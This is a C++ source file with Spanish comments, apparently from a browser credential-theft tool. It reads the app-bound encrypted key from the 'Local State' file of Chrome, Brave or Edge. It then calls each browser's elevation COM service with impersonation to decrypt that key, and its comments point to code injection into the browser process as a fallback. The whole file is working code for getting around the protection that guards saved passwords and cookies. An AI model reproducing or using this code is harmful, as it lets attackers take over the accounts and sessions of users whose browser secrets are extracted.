#include "appbound.h"
#include "../utils/crypto.h"
#include <windows.h>
#include <objbase.h>
#include <oleauto.h>
#include <fstream>
#include <cstring>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")

struct IElevator : public IUnknown {
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(const WCHAR*, const WCHAR*,
                                                           const WCHAR*, const WCHAR*,
                                                           DWORD, ULONG_PTR*) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(int, BSTR, BSTR*, DWORD*) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(BSTR, BSTR*, DWORD*) = 0;
};

// Edge expone DecryptData en el slot 8 del vtable (3 metodos base extra
// IElevatorEdgeBase antes de los 3 metodos conocidos). Ver xaitax/Chrome-App-Bound-Encryption-Decryption.
struct IEdgeBasePlaceholder : public IUnknown {
    virtual HRESULT STDMETHODCALLTYPE EdgeBase1(void) = 0;
    virtual HRESULT STDMETHODCALLTYPE EdgeBase2(void) = 0;
    virtual HRESULT STDMETHODCALLTYPE EdgeBase3(void) = 0;
};

struct IEdgeElevator : public IEdgeBasePlaceholder {
    virtual HRESULT STDMETHODCALLTYPE RunRecoveryCRXElevated(const WCHAR*, const WCHAR*,
                                                           const WCHAR*, const WCHAR*,
                                                           DWORD, ULONG_PTR*) = 0;
    virtual HRESULT STDMETHODCALLTYPE EncryptData(int, BSTR, BSTR*, DWORD*) = 0;
    virtual HRESULT STDMETHODCALLTYPE DecryptData(BSTR, BSTR*, DWORD*) = 0;
};

static bool ReadAppBoundBlob(const std::string& appDir, std::vector<uint8_t>& blob) {
    blob.clear();
    std::ifstream f(appDir + "\\Local State", std::ios::binary);
    if (!f) return false;
    std::string body((std::istreambuf_iterator<char>(f)), std::istreambuf_iterator<char>());
    const std::string tag = "\"app_bound_encrypted_key\":\"";
    size_t p = body.find(tag);
    if (p == std::string::npos) {
        size_t o = body.find("\"os_crypt\":");
        if (o == std::string::npos) return false;
        p = body.find(tag, o);
        if (p == std::string::npos) return false;
    }
    p += tag.size();
    size_t q = body.find('"', p);
    if (q == std::string::npos) return false;
    std::vector<uint8_t> raw = B64Decode(body.substr(p, q - p));
    if (raw.size() < 4 || memcmp(raw.data(), "APPB", 4) != 0) return false;
    blob.assign(raw.begin() + 4, raw.end());
    return true;
}

bool HasAppBoundKey(const std::string& appDir) {
    std::vector<uint8_t> b;
    return ReadAppBoundBlob(appDir, b) && !b.empty();
}

static bool TryClsidStd(const std::vector<uint8_t>& blob, const wchar_t* clsidStr,
                       const wchar_t* iidStr, std::vector<uint8_t>& key) {
    CLSID clsid;
    IID iid;
    if (FAILED(CLSIDFromString(clsidStr, &clsid))) return false;
    if (FAILED(IIDFromString(iidStr, &iid))) return false;
    if (FAILED(CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED))) return false;
    bool ok = false;
    IElevator* p = nullptr;
    HRESULT hc = CoCreateInstance(clsid, nullptr, CLSCTX_LOCAL_SERVER, iid, (void**)&p);
    if (SUCCEEDED(hc) && p) {
        CoSetProxyBlanket((IUnknown*)p, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                          COLE_DEFAULT_PRINCIPAL, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                          RPC_C_IMP_LEVEL_IMPERSONATE, nullptr, EOAC_DYNAMIC_CLOAKING);
        BSTR bin = SysAllocStringByteLen((const char*)blob.data(), (UINT)blob.size());
        if (bin) {
            BSTR bout = nullptr;
            DWORD err = 0;
            HRESULT hd = p->DecryptData(bin, &bout, &err);
            if (SUCCEEDED(hd) && bout
                && SysStringByteLen(bout) == 32) {
                key.assign((uint8_t*)bout, (uint8_t*)bout + 32);
                ok = true;
            }
            if (bout) SysFreeString(bout);
            SysFreeString(bin);
        }
        p->Release();
    }
    RevertToSelf();
    CoUninitialize();
    return ok;
}

static bool TryClsidEdge(const std::vector<uint8_t>& blob, const wchar_t* clsidStr,
                         const wchar_t* iidStr, std::vector<uint8_t>& key) {
    CLSID clsid;
    IID iid;
    if (FAILED(CLSIDFromString(clsidStr, &clsid))) return false;
    if (FAILED(IIDFromString(iidStr, &iid))) return false;
    if (FAILED(CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED))) return false;
    bool ok = false;
    IEdgeElevator* p = nullptr;
    HRESULT hc = CoCreateInstance(clsid, nullptr, CLSCTX_LOCAL_SERVER, iid, (void**)&p);
    if (SUCCEEDED(hc) && p) {
        CoSetProxyBlanket((IUnknown*)p, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                          COLE_DEFAULT_PRINCIPAL, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                          RPC_C_IMP_LEVEL_IMPERSONATE, nullptr, EOAC_DYNAMIC_CLOAKING);
        BSTR bin = SysAllocStringByteLen((const char*)blob.data(), (UINT)blob.size());
        if (bin) {
            BSTR bout = nullptr;
            DWORD err = 0;
            HRESULT hd = p->DecryptData(bin, &bout, &err);
            if (SUCCEEDED(hd) && bout
                && SysStringByteLen(bout) == 32) {
                key.assign((uint8_t*)bout, (uint8_t*)bout + 32);
                ok = true;
            }
            if (bout) SysFreeString(bout);
            SysFreeString(bin);
        }
        p->Release();
    }
    RevertToSelf();
    CoUninitialize();
    return ok;
}

static bool TryClsid(const std::vector<uint8_t>& blob, const wchar_t* clsidStr,
                     std::vector<uint8_t>& key, long& hrOut, unsigned long& errOut) {
    // Wrapper legacy: intenta IElevator2Chrome y luego IElevator clasico.
    const wchar_t* kBase = L"{A949CB4E-C4F9-44C4-B213-6BF8AA9AC69C}";
    const wchar_t* kV2 = L"{1BF5208B-295F-4992-B5F4-3A9BB6494838}";
    hrOut = 0;
    errOut = 0;
    if (TryClsidStd(blob, clsidStr, kV2, key)) return true;
    return TryClsidStd(blob, clsidStr, kBase, key);
}

std::vector<uint8_t> TryAppBoundKey(const std::string& appDir, bool braveFirst) {
    std::vector<uint8_t> blob;
    std::vector<uint8_t> key;
    if (!ReadAppBoundBlob(appDir, blob)) return key;
    const wchar_t* chrome = L"{708860E0-F641-4611-8895-7D867DD3675B}";
    const wchar_t* brave = L"{576B31AF-6369-4B6B-8560-E4B203A97A8B}";
    const wchar_t* edge = L"{1FCBE96C-1697-43AF-9140-2897C7C69767}";
    // IIDs: DecryptData conserva offset entre IElevator e IElevator2, asi que
    // basta con pedir la IID nueva con el mismo vtable para Chrome/Brave.
    const wchar_t* kBase = L"{A949CB4E-C4F9-44C4-B213-6BF8AA9AC69C}";
    const wchar_t* kChrome = L"{463ABECF-410D-407F-8AF5-0DF35A005CC8}";
    const wchar_t* kChromeV2 = L"{1BF5208B-295F-4992-B5F4-3A9BB6494838}";
    const wchar_t* kEdge = L"{C9C2B807-7731-4F34-81B7-44FF7779522B}";
    const wchar_t* kEdgeV2 = L"{8F7B6792-784D-4047-845D-1782EFBEF205}";
    long hr = 0;
    unsigned long er = 0;
    // Edge primero con su propio vtable (slot 8). Si el llamante no esta en el
    // directorio de Edge esto falla por validacion de ruta: es esperado fuera
    // del proceso del navegador, el fallback real es la inyeccion (inject.cpp).
    if (TryClsidEdge(blob, edge, kEdgeV2, key)) return key;
    if (TryClsidEdge(blob, edge, kEdge, key)) return key;
    if (braveFirst) {
        if (TryClsidStd(blob, brave, kChromeV2, key)) return key;
        if (TryClsidStd(blob, brave, kBase, key)) return key;
        if (TryClsidStd(blob, chrome, kChromeV2, key)) return key;
        if (TryClsidStd(blob, chrome, kChrome, key)) return key;
        TryClsidStd(blob, chrome, kBase, key);
    } else {
        if (TryClsidStd(blob, chrome, kChromeV2, key)) return key;
        if (TryClsidStd(blob, chrome, kChrome, key)) return key;
        if (TryClsidStd(blob, chrome, kBase, key)) return key;
        if (TryClsidStd(blob, brave, kChromeV2, key)) return key;
        TryClsidStd(blob, brave, kBase, key);
    }
    (void)hr;
    (void)er;
    return key;
}
